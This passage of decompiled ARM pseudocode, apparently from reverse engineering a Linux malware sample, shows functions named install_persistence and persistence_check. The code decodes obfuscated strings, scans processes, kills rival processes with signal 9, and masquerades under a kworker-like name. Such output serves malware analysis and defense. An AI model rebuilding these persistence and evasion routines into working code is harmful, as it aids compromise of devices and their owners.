              (*(int *)(DAT_000260e8 + 0x267fc) == 0)) &&
             ((*(char *)(DAT_000260ec + 0x26814) != '\0' &&
              (*(char *)(DAT_000260ec + 0x28814) != '\0')))) {
            iVar2 = FUN_0004b150(DAT_000260ec + 0x26814,&local_2170);
            pcVar28 = local_2230;
            uVar6 = DAT_000260f4;
            pbVar27 = (byte *)(DAT_000260f0 + 0x26844);
            do {
              uVar11 = (uVar6 + DAT_00026124 + (uVar6 + DAT_00026124 >> 0xd)) * DAT_00026128;
              uVar11 = uVar11 + (uVar11 >> 0x11) & 7;
              uVar25 = (uVar6 + (uVar6 >> 0xd)) * DAT_00026128;
              uVar6 = uVar6 + 0x85ebca6b;
              *pcVar28 = (*pbVar27 << (8 - uVar11 & 0xff) | *pbVar27 >> uVar11) -
                         ((char)uVar25 + (char)(uVar25 >> 0x11));
              pcVar28 = pcVar28 + 1;
              pbVar27 = pbVar27 + 1;
            } while (uVar6 != DAT_000260f8);
            local_2222 = 0;
            uVar11 = FUN_0004b150(local_2230,&local_20d8);
            uVar6 = DAT_00026104;
            if (uVar11 == 0 || iVar2 == 0) {
              pbVar27 = (byte *)(DAT_000260fc + 0x268f8);
              pcVar28 = local_2338;
              uVar25 = DAT_00026100;
              do {
                uVar29 = (uVar25 + DAT_00026124 + (uVar25 + DAT_00026124 >> 0xd)) * DAT_00026128;
                uVar29 = uVar29 + (uVar29 >> 0x11) & 7;
                uVar18 = (uVar25 + (uVar25 >> 0xd)) * DAT_00026128;
                uVar25 = uVar25 + 0x85ebca6b;
                *pcVar28 = (*pbVar27 << (8 - uVar29 & 0xff) | *pbVar27 >> uVar29) -
                           ((char)uVar18 + (char)(uVar18 >> 0x11));
                pbVar27 = pbVar27 + 1;
                pcVar28 = pcVar28 + 1;
              } while (uVar25 != uVar6);
              local_2333 = 0;
              iVar19 = FUN_00045094(local_2338);
              iVar10 = DAT_00026108;
              if (iVar19 != 0) {
                pcVar28 = local_21d0;
LAB_00026988:
                iVar3 = FUN_000450dc(iVar19);
                if (iVar3 == 0) {
                  FUN_00045070(iVar19);
                  iVar2 = FUN_0004a824();
                  if (iVar2 != 0) goto LAB_00025ddc;
                  FUN_0004f414();
                  ppuVar8 = &local_1040;
                  uVar6 = DAT_00026118;
                  pbVar27 = (byte *)(DAT_00026114 + 0x26be4);
                  do {
                    uVar11 = DAT_00026128 * (uVar6 + DAT_00026124 + (uVar6 + DAT_00026124 >> 0xd));
                    bVar1 = *pbVar27;
                    pcVar28 = (char *)(uint)bVar1;
                    uVar11 = uVar11 + (uVar11 >> 0x11) & 7;
                    uVar25 = DAT_00026128 * (uVar6 + (uVar6 >> 0xd));
                    uVar6 = uVar6 + DAT_00026120;
                    iVar2 = uVar25 + (uVar25 >> 0x11);
                    *(byte *)ppuVar8 =
                         (bVar1 << (8 - uVar11 & 0xff) | bVar1 >> uVar11) - (char)iVar2;
                    ppuVar8 = (undefined4 **)((int)ppuVar8 + 1);
                    pbVar27 = pbVar27 + 1;
                  } while (uVar6 != DAT_0002611c);
                  local_1037 = 0;
                  iVar19 = open(&local_1040,2);
                  if (-1 < iVar19) {
                    FUN_0004f240(iVar19,0);
                    FUN_0004f240(iVar19,1);
                    FUN_0004f240(iVar19,2);
                    if (2 < iVar19) {
                      close(iVar19);
                    }
                  }
                  FUN_0004a760(DAT_0002612c + 0x26c64,DAT_0002612c + 0x26c64,DAT_0002612c + 0x28c64,
                               0);
                  FUN_0004f1fc(1);
                  puVar23 = extraout_r2;
                  iVar3 = extraout_r3;
                  uVar11 = uVar15;
LAB_00026c78:
                  if (local_fdc == local_210c && local_fe0 == local_2110) goto LAB_00026c94;
LAB_00026a0c:
                  if (uVar11 != 0) goto LAB_00026988;
                }
                else {
                  if (9 < *(byte *)(iVar3 + 0x13) - 0x30) goto LAB_00026988;
                  iVar3 = FUN_0004be24(iVar3 + 0x13);
                  iVar24 = FUN_0004f2a4();
                  if (iVar3 == iVar24) goto LAB_00026988;
                  snprintf(pcVar28,0x40,*(undefined4 *)(iVar10 + 0x269a0),iVar3);
                  iVar3 = FUN_0004b150(pcVar28,&local_1040);
                  if (iVar3 != 0) goto LAB_00026988;
                  puVar23 = local_1040;
                  iVar3 = iStack_103c;
                  if (iVar2 == 0) {
                    if (local_216c == iStack_103c && local_2170 == local_1040) goto LAB_00026c78;
                    goto LAB_00026a0c;
                  }
                }
                if ((local_20d4 != iVar3 || local_20d8 != puVar23) ||
                   (local_fdc != local_2074 || local_fe0 != local_2078)) goto LAB_00026988;
LAB_00026c94:
                FUN_00045070(iVar19);
              }
            }
          }
        }
        else {
          uVar6 = uVar15 * (DAT_00026064 + 0x962fb1f4);
          if ((uVar6 >> 2 | uVar6 * 0x40000000) <= DAT_00026068) {
            persistence_check();
          }
          if (uVar15 != 0) goto LAB_000267dc;
        }
LAB_00025ddc:
        uVar15 = uVar15 + 1;
        iVar10 = DAT_0002606c + 0x25df4;
        piVar9 = (int *)(DAT_00026070 + 0x25df8);
        iVar2 = DAT_00026074 + 0x25e00;
LAB_00025e08:
        iVar19 = FUN_0004a9ac(0xffffffff,&local_20d8,1);
        if (0 < iVar19) {
          iVar3 = *piVar9;
          if (0 < iVar3) {
            iVar24 = 0;
            do {
              if (*(int *)(iVar2 + iVar24 * 0x10) == iVar19) {
                if ((((uint)local_20d8 & 0x7f) == 0) || (((uint)local_20d8 & 0xffff) - 1 < 0xff)) {
                  if (iVar24 < iVar3) {
                    puVar23 = (undefined4 *)(iVar10 + (iVar3 + -1) * 0x10);
                    *(int *)(DAT_000260d8 + 0x267b0) = iVar3 + -1;
                    uVar7 = puVar23[1];
                    uVar12 = puVar23[2];
                    uVar16 = puVar23[3];
                    puVar17 = (undefined4 *)(iVar10 + iVar24 * 0x10);
                    *puVar17 = *puVar23;
                    puVar17[1] = uVar7;
                    puVar17[2] = uVar12;
                    puVar17[3] = uVar16;
                  }
                }
                else if (0x7f00 < (short)(((uint)local_20d8 & 0xffff) * 0x10001 >> 8)) {
                  iVar3 = iVar2 + iVar24 * 0x10;
                  uVar6 = (int)local_20d8 >> 8 & 0xff;
                  if (*(int *)(iVar3 + 0xc) == 0) {
                    FUN_00045964(0x4200,iVar19,0,1);
                    *(undefined4 *)(iVar3 + 0xc) = 1;
                  }
                  if (uVar6 == 0x85) {
                    iVar3 = DAT_0002610c + 0x26a64 + iVar24 * 0x10;
                    if (*(int *)(iVar3 + 4) == 0) {
                      *(undefined4 *)(iVar3 + 4) = 1;
                      iVar3 = FUN_00045964(0xc,iVar19,0,&local_1040);
                      uVar6 = 0;
                      if ((-1 < iVar3) && (local_1024 == 0x58)) {
                        local_1024 = 0x14;
                        uVar6 = FUN_00045964(0xd,iVar19,0,&local_1040);
                        uVar6 = ~uVar6 >> 0x1f;
                      }
                    }
                    else {
                      *(undefined4 *)(iVar3 + 4) = 0;
                      if ((*(int *)(iVar3 + 8) != 0) &&
                         (iVar3 = FUN_00045964(0xc,iVar19,0,&local_1040), iVar3 == 0)) {
                        local_1040 = (undefined4 *)0xffffffff;
                        FUN_00045964(0xd,iVar19,0,&local_1040);
                      }
                      uVar6 = 0;
                    }
                    *(uint *)(DAT_00026110 + iVar24 * 0x10 + 0x26abc) = uVar6;
                    FUN_00045964(0x18,iVar19,0);
                  }
                  else if (uVar6 == 5) {
                    FUN_00045964(0x18,iVar19,0);
                  }
                  else {
                    if (uVar6 == 0x13) {
                      uVar6 = 0;
                    }
                    FUN_00045964(0x18,iVar19,0,uVar6);
                  }
                }
                break;
              }
              iVar24 = iVar24 + 1;
            } while (iVar24 != iVar3);
          }
          goto LAB_00025e08;
        }
        FUN_0004f504(DAT_000260d4);
      } while( true );
    }
  }
  else {
    do {
      iVar10 = FUN_000450dc(iVar2);
      if (iVar10 == 0) {
        FUN_00045070(iVar2);
        goto LAB_00025d38;
      }
    } while ((((9 < *(byte *)(iVar10 + 0x13) - 0x30) ||
              (iVar10 = FUN_0004be24(iVar10 + 0x13), iVar10 < 2)) ||
             (iVar19 = FUN_0004f2a4(), iVar10 == iVar19)) ||
            ((iVar10 = FUN_000218a4(iVar10,&local_1040), iVar10 != 0 ||
             (iVar10 = FUN_0004c884(&local_1040,&local_20d8), iVar10 != 0))));
    FUN_00045070(iVar2);
  }
  return;
}

/* ==== install_persistence  @0x00024490 ==== */
void install_persistence(void)

{
  int iVar1;
  char *pcVar2;
  byte *pbVar3;
  int iVar4;
  int *extraout_r1;
  byte bVar5;
  byte bVar6;
  uint uVar7;
  uint uVar8;
  char *pcVar9;
  int *piVar10;
  uint uVar11;
  int iVar12;
  int iVar13;
  int iVar14;
  uint uVar15;
  bool bVar16;
  undefined8 uVar17;
  undefined4 local_205c;
  char local_2058 [17];
  undefined1 local_2047;
  char cStack_2045;
  char local_2044 [35];
  undefined1 local_2021;
  int local_2020;
  undefined4 uStack_201c;
  int iStack_2018;
  undefined2 local_2014;
  undefined1 local_2012;
  int aiStack_1020 [1024];
  
  uVar7 = DAT_00024f40;
  uVar11 = DAT_00024f3c;
  iVar13 = DAT_00024ef4;
  iVar12 = DAT_00024ef0;
  iVar4 = DAT_00024eec;
  if (*(int *)(DAT_00024e6c + 0x244a0) == 0) {
    pbVar3 = (byte *)(DAT_00024f34 + 0x24d37);
    pcVar2 = (char *)(DAT_00024f38 + 0x24d3b);
    *(int *)(DAT_00024e6c + 0x244a0) = 1;
    do {
      uVar8 = iVar4 * (uVar11 + iVar12 + (uVar11 + iVar12 >> 0xd));
      uVar15 = iVar4 * (uVar11 + (uVar11 >> 0xd));
      pbVar3 = pbVar3 + 1;
      uVar8 = uVar8 + (uVar8 >> 0x11) & 7;
      uVar11 = uVar11 + iVar13;
      pcVar2 = pcVar2 + 1;
      *pcVar2 = (*pbVar3 << (8 - uVar8 & 0xff) | *pbVar3 >> uVar8) -
                ((char)uVar15 + (char)(uVar15 >> 0x11));
      iVar1 = DAT_00024f48;
      iVar14 = DAT_00024f44;
    } while (uVar11 != uVar7);
    pcVar2 = (char *)(DAT_00024f44 + 0x24db4);
    *(undefined1 *)(DAT_00024f44 + 0x24e59) = 0;
    iVar4 = DAT_00024f4c;
    *(char **)(iVar1 + 0x24dc4) = pcVar2;
    iVar12 = 1;
    do {
      pcVar9 = pcVar2 + 1;
      bVar16 = iVar12 == 9;
      if (iVar12 < 10) {
        bVar16 = *pcVar2 == '\0';
      }
      if (bVar16) {
        *(char **)(iVar4 + 0x24dd4 + iVar12 * 4) = pcVar9;
        iVar12 = iVar12 + 1;
      }
      pcVar2 = pcVar9;
    } while ((char *)(iVar14 + 0x24e59) != pcVar9);
  }
  iVar4 = *(int *)(DAT_00024e70 + 0x244c0);
  *(undefined4 *)(DAT_00024e74 + 0x244c8) = 1;
  if (iVar4 != 0) {
    local_2044[0] = s__pro_kworker_u4_9__00024f20[0];
    local_2044[1] = s__pro_kworker_u4_9__00024f20[1];
    local_2044[2] = s__pro_kworker_u4_9__00024f20[2];
    local_2044[3] = s__pro_kworker_u4_9__00024f20[3];
    local_2020._0_1_ = s__pro_kworker_u4_9__00024f20[4];
    local_2020._1_1_ = s__pro_kworker_u4_9__00024f20[5];
    local_2020._2_1_ = s__pro_kworker_u4_9__00024f20[6];
    local_2020._3_1_ = s__pro_kworker_u4_9__00024f20[7];
    uStack_201c._0_1_ = s__pro_kworker_u4_9__00024f20[8];
    uStack_201c._1_1_ = s__pro_kworker_u4_9__00024f20[9];
    uStack_201c._2_1_ = s__pro_kworker_u4_9__00024f20[10];
    uStack_201c._3_1_ = s__pro_kworker_u4_9__00024f20[0xb];
    iStack_2018._0_1_ = s__pro_kworker_u4_9__00024f20[0xc];
    iStack_2018._1_1_ = s__pro_kworker_u4_9__00024f20[0xd];
    iStack_2018._2_1_ = s__pro_kworker_u4_9__00024f20[0xe];
    iStack_2018._3_1_ = s__pro_kworker_u4_9__00024f20[0xf];
    local_2044[4] = 'c';
    local_2044[5] = '\0';
    local_2014 = (undefined2)ram0x00024f30;
    local_2012 = 0;
    iVar4 = FUN_00045094(local_2044);
    if (iVar4 != 0) {
      uVar17 = FUN_0004f2a4();
      iVar12 = (int)uVar17;
      piVar10 = (int *)((ulonglong)uVar17 >> 0x20);
      while( true ) {
        uVar17 = FUN_000450dc(iVar4,piVar10);
        iVar13 = (int)uVar17;
        if (iVar13 == 0) break;
        piVar10 = (int *)((ulonglong)uVar17 >> 0x20);
        if (*(byte *)(iVar13 + 0x13) - 0x30 < 10) {
          iVar14 = FUN_0004be24(iVar13 + 0x13);
          bVar16 = SBORROW4(iVar12,iVar14);
          iVar13 = iVar12 - iVar14;
          if (iVar12 != iVar14) {
            bVar16 = SBORROW4(iVar14,1);
            iVar13 = iVar14 + -1;
          }
          piVar10 = aiStack_1020;
          if (((iVar12 != iVar14 && iVar14 != 1) && iVar13 < 0 == bVar16) &&
             (iVar13 = FUN_000218a4(), piVar10 = &local_2020, iVar13 == 0)) {
            iVar13 = FUN_0004c884(aiStack_1020);
            piVar10 = (int *)0x12;
            if (iVar13 == 0) {
              FUN_0004abe8(iVar14);
              FUN_0004abe8(iVar14,9);
              piVar10 = extraout_r1;
            }
          }
        }
      }
      FUN_00045070(iVar4);
    }
  }
  piVar10 = (int *)(DAT_00024e78 + 0x244e0);
  if (-1 < *piVar10) {
    write(*piVar10,DAT_00024e7c + 0x244f8,1);
    close(*piVar10);
    *piVar10 = -1;
  }
  iVar4 = DAT_00024e84;
  if (*(int *)(DAT_00024e80 + 0x24514) == 0) {
    return;
  }
  if (*(int *)(DAT_00024e84 + 0x286ac) != 0) {
    local_205c = DAT_00024e84 + 0x275ec;
    FUN_00022828(*(undefined4 *)(DAT_00024e84 + 0x286c8));
    FUN_00022828(*(undefined4 *)(iVar4 + 0x286cc),local_205c);
    FUN_00022828(*(undefined4 *)(iVar4 + 0x286d0),local_205c);
    FUN_00022828(*(undefined4 *)(iVar4 + 0x286ec),local_205c);
    FUN_00022828(*(undefined4 *)(iVar4 + 0x286f0),local_205c);
    FUN_00022828(*(undefined4 *)(iVar4 + 0x286f4),local_205c);
    iVar4 = DAT_00024e88;
    uVar11 = 0xfffffff9;
    iVar12 = DAT_00024e88 + 0x28734;
    do {
      uVar7 = uVar11;
      if (2 < uVar11) {
        uVar7 = uVar11 - 9;
      }
      if ((((2 < uVar7) && (pcVar2 = *(char **)(iVar12 + uVar11 * 4), pcVar2 != (char *)0x0)) &&
          (*pcVar2 != '\0')) &&
         (*(char *)(iVar4 + 0x24598) != '\0' || *(char *)(iVar4 + 0x25598) != '\0')) {
        FUN_00021a84();
      }
      uVar11 = uVar11 + 1;
    } while (uVar11 != 0xe);
  }
  local_2020 = DAT_00024e90;
  iStack_2018 = DAT_00024e90 + -0x210f5c3;
  uStack_201c = DAT_00024e94;
  local_2014 = 0x6c;
  if (*(char *)(DAT_00024e8c + 0x245f8) != '\0' || *(char *)(DAT_00024e8c + 0x255f8) != '\0') {
    FUN_00021a84(&local_2020);
  }
  FUN_000229f0();
  iVar4 = DAT_00024e9c;
  if (*(int *)(DAT_00024e98 + 0x24640) == 0) {
    bVar5 = *(byte *)(DAT_00024ee0 + 0x259ec);
    bVar6 = bVar5 | *(byte *)(DAT_00024ee0 + 0x249ec);
  }
  else {
    iVar13 = DAT_00024e9c + 0x2771c;
    FUN_00021970(0,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(2,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(3,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(4,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(5,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(6,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(7,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(8,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(9,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(10,aiStack_1020);
    FUN_00022828(aiStack_1020,iVar13);
    FUN_00021970(0xb,aiStack_1020);
    iVar12 = DAT_00024ea0;
    FUN_00022828(aiStack_1020,iVar13);
    iVar13 = DAT_00024ea8;
    iVar14 = iVar4 + 0x2665c;
    snprintf(aiStack_1020,0x1000,DAT_00024ea4 + 0x2478c,*(undefined4 *)(iVar12 + 0x24780),iVar14
                );
    FUN_00022828(aiStack_1020,0);
    snprintf(aiStack_1020,0x1000,*(undefined4 *)(iVar13 + 0x247c0),
                 *(undefined4 *)(iVar12 + 0x247ac),iVar14);
    FUN_00022828(aiStack_1020,0);
    snprintf(aiStack_1020,0x1000,*(undefined4 *)(iVar13 + 0x247c4),
                 *(undefined4 *)(iVar12 + 0x247b0),iVar14);
    FUN_00022828(aiStack_1020,0);
    if (((*(char **)(iVar12 + 0x247b4) != (char *)0x0) && (**(char **)(iVar12 + 0x247b4) != '\0'))
       && (*(char *)(iVar4 + 0x2465c) != '\0' || *(char *)(iVar4 + 0x2565c) != '\0')) {
      FUN_00021a84();
    }
    if (((*(char **)(DAT_00024eac + 0x24868) != (char *)0x0) &&
        (**(char **)(DAT_00024eac + 0x24868) != '\0')) &&
       (*(char *)(DAT_00024eb0 + 0x24850) != '\0' || *(char *)(DAT_00024eb0 + 0x25850) != '\0')) {
      FUN_00021a84();
    }
    if (((*(char **)(DAT_00024eb4 + 0x248ac) != (char *)0x0) &&
        (**(char **)(DAT_00024eb4 + 0x248ac) != '\0')) &&
       (*(char *)(DAT_00024eb8 + 0x24890) != '\0' || *(char *)(DAT_00024eb8 + 0x25890) != '\0')) {
      FUN_00021a84();
    }
    if (((*(char **)(DAT_00024ebc + 0x248f0) != (char *)0x0) &&
        (**(char **)(DAT_00024ebc + 0x248f0) != '\0')) &&
       (*(char *)(DAT_00024ec0 + 0x248d0) != '\0' || *(char *)(DAT_00024ec0 + 0x258d0) != '\0')) {
      FUN_00021a84();
    }
    if (((*(char **)(DAT_00024ec4 + 0x24934) != (char *)0x0) &&
        (**(char **)(DAT_00024ec4 + 0x24934) != '\0')) &&
       (*(char *)(DAT_00024ec8 + 0x24910) != '\0' || *(char *)(DAT_00024ec8 + 0x25910) != '\0')) {
      FUN_00021a84();
    }
    if (((*(char **)(DAT_00024ecc + 0x24978) != (char *)0x0) &&
        (**(char **)(DAT_00024ecc + 0x24978) != '\0')) &&
       (*(char *)(DAT_00024ed0 + 0x24950) != '\0' || *(char *)(DAT_00024ed0 + 0x25950) != '\0')) {
      FUN_00021a84();
    }
    iVar12 = DAT_00024ed8;
    iVar4 = DAT_00024ed4;
    iVar13 = DAT_00024ed4 + 0x27a34;
    FUN_00022828(*(undefined4 *)(DAT_00024ed8 + 0x249c8),iVar13);
    FUN_00022828(*(undefined4 *)(iVar12 + 0x249cc),iVar13);
    if (*(char **)(DAT_00024edc + 0x249a0) == (char *)0x0) {
      bVar5 = *(byte *)(iVar4 + 0x25974);
      bVar6 = bVar5 | *(byte *)(iVar4 + 0x24974);
    }
    else {
      bVar5 = *(byte *)(iVar4 + 0x25974);
      bVar6 = bVar5 | *(byte *)(iVar4 + 0x24974);
      if (**(char **)(DAT_00024edc + 0x249a0) != '\0') {
        if (bVar6 == 0) goto LAB_00024c48;
        FUN_00021a84();
        bVar5 = *(byte *)(iVar4 + 0x25974);
        bVar6 = bVar5 | *(byte *)(iVar4 + 0x24974);
      }
    }
  }
  if (bVar6 != 0) {
    pbVar3 = (byte *)(DAT_00024ee4 + 0x24a0b);
    pcVar2 = &cStack_2045;
    uVar11 = DAT_00024ee8;
    do {
      uVar7 = DAT_00024eec * (uVar11 + DAT_00024ef0 + (uVar11 + DAT_00024ef0 >> 0xd));
      pbVar3 = pbVar3 + 1;
      uVar7 = uVar7 + (uVar7 >> 0x11) & 7;
      uVar15 = DAT_00024eec * (uVar11 + (uVar11 >> 0xd));
      uVar11 = uVar11 + DAT_00024ef4;
      pcVar2 = pcVar2 + 1;
      *pcVar2 = (*pbVar3 << (8 - uVar7 & 0xff) | *pbVar3 >> uVar7) -
                ((char)uVar15 + (char)(uVar15 >> 0x11));
    } while (uVar11 != DAT_00024ef8);
    pbVar3 = (byte *)(DAT_00024efc + 0x24a77);
    pcVar2 = (char *)((int)&local_205c + 3);
    local_2021 = 0;
    uVar11 = DAT_00024f00;
    do {
      uVar7 = DAT_00024eec * (uVar11 + DAT_00024ef0 + (uVar11 + DAT_00024ef0 >> 0xd));
      pbVar3 = pbVar3 + 1;
      uVar7 = uVar7 + (uVar7 >> 0x11) & 7;
      uVar15 = DAT_00024eec * (uVar11 + (uVar11 >> 0xd));
      uVar11 = uVar11 + DAT_00024ef4;
      pcVar2 = pcVar2 + 1;
      *pcVar2 = (*pbVar3 << (8 - uVar7 & 0xff) | *pbVar3 >> uVar7) -
                ((char)uVar15 + (char)(uVar15 >> 0x11));
    } while (uVar11 != DAT_00024f04);
    local_2047 = 0;
    iVar4 = strlen(local_2044);
    iVar12 = strlen(local_2058);
    pcVar2 = local_2058 + iVar12 + 1;
    iVar12 = strlen(pcVar2);
    FUN_00045914(0,local_2058,0,0x20,0);
    FUN_00045914(0,pcVar2,0,DAT_00024f08,0);
    FUN_00045914(0,pcVar2 + iVar12 + 1,0,0x20,0);
    if (*(char *)(DAT_00024f0c + 0x26b74) != '\0') {
      iVar13 = snprintf(aiStack_1020,0x1000,*(undefined4 *)(DAT_00024f50 + 0x24e24),local_2058,
                            DAT_00024f0c + 0x26b74);
      if (iVar13 - 1U <= DAT_00024f54) {
        FUN_0004f4f0(aiStack_1020);
      }
    }
    if ((local_2044[iVar4 + 1] != '\0') &&
       (*(char *)(DAT_00024f10 + 0x24b98) != '\0' || *(char *)(DAT_00024f10 + 0x25b98) != '\0')) {
      FUN_00021a84(local_2044 + iVar4 + 1);
    }
    FUN_0004f4e0();
    FUN_00045914(0,local_2058,0,0x21,0);
    iVar4 = DAT_00024f18;
    FUN_00045914(0,pcVar2,0,DAT_00024f14,0);
    FUN_00045914(0,pcVar2 + iVar12 + 1,0,0x21,0);
    if (*(char *)(iVar4 + 0x24bf8) != '\0') {
      FUN_0004f4f0(iVar4 + 0x24bf8);
    }
    bVar5 = *(byte *)(iVar4 + 0x25bf8);
  }
  if (bVar5 != 0) {
    iVar12 = DAT_00024f1c + 0x25c34;
    iVar4 = FUN_0004c884(iVar12,DAT_00024f1c + 0x24c34);
    if (iVar4 != 0) {
      FUN_0004f4f0(iVar12);
    }
  }
LAB_00024c48:
  FUN_0004f4e0();
  return;
}

/* ==== persistence_check  @0x00022c48 ==== */
void persistence_check(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int iVar9;
  char *pcVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  byte *pbVar14;
  undefined4 local_e8;
  undefined2 local_e4;
  undefined1 auStack_d8 [63];
  char cStack_99;
  char local_98 [108];
  undefined1 local_2c;
  
  if (*(int *)(DAT_00022e50 + 0x22c54) == 0) {
    return;
  }
  local_e8 = DAT_00022e54;
  local_e4 = 99;
  iVar7 = FUN_00045094(&local_e8);
  uVar6 = DAT_00022e6c;
  iVar5 = DAT_00022e68;
  iVar4 = DAT_00022e64;
  iVar3 = DAT_00022e60;
  iVar2 = DAT_00022e5c;
  iVar1 = DAT_00022e58;
  if (iVar7 != 0) {
LAB_00022cac:
    iVar8 = FUN_000450dc(iVar7);
    if (iVar8 != 0) {
      if ((((*(byte *)(iVar8 + 0x13) - 0x30 < 10) && (iVar8 = FUN_0004be24(iVar8 + 0x13), 1 < iVar8)
           ) && (iVar9 = FUN_0004f2a4(), iVar9 != iVar8)) &&
         (iVar9 = FUN_0004f2b4(), iVar9 != iVar8)) {
        iVar9 = FUN_000218a4(iVar8,auStack_d8);
        if (iVar9 == 0) {
          pbVar14 = (byte *)(iVar1 + 0x22c93);
          pcVar10 = &cStack_99;
          uVar11 = DAT_00022e70;
          do {
            uVar12 = iVar2 * (uVar11 + iVar4 + (uVar11 + iVar4 >> 0xd));
            pbVar14 = pbVar14 + 1;
            uVar13 = uVar12 + (uVar12 >> 0x11) & 7;
            uVar12 = iVar2 * (uVar11 + (uVar11 >> 0xd));
            uVar11 = uVar11 + iVar5;
            pcVar10 = pcVar10 + 1;
            *pcVar10 = (*pbVar14 << (8 - uVar13 & 0xff) | *pbVar14 >> uVar13) -
                       ((char)uVar12 + (char)(uVar12 >> 0x11));
          } while (uVar11 != uVar6);
          local_2c = 0;
          if (local_98[0] != '\0') {
            pcVar10 = local_98;
            do {
              iVar9 = FUN_0004c884(auStack_d8,pcVar10);
              if (iVar9 == 0) {
                iVar9 = FUN_00022370(iVar8);
                if (iVar9 == 0) {
                  snprintf(local_98,0x40,*(undefined4 *)(iVar3 + 0x22cd4),iVar8);
                  iVar9 = FUN_00045094(local_98);
                  if (iVar9 == 0) {
                    FUN_000217e0(iVar8);
                  }
                  else {
                    while( true ) {
                      iVar8 = FUN_000450dc(iVar9);
                      if (iVar8 == 0) break;
                      if (*(byte *)(iVar8 + 0x13) - 0x30 < 10) {
                        FUN_0004be24(iVar8 + 0x13);
                        FUN_000217e0();
                      }
                    }
                    FUN_00045070(iVar9);
                  }
                }
                break;
              }
              iVar9 = strlen(pcVar10);
              pcVar10 = pcVar10 + iVar9 + 1;
            } while (*pcVar10 != '\0');
          }
        }
      }
      goto LAB_00022cac;
    }
    FUN_00045070(iVar7);
  }
  return;
}
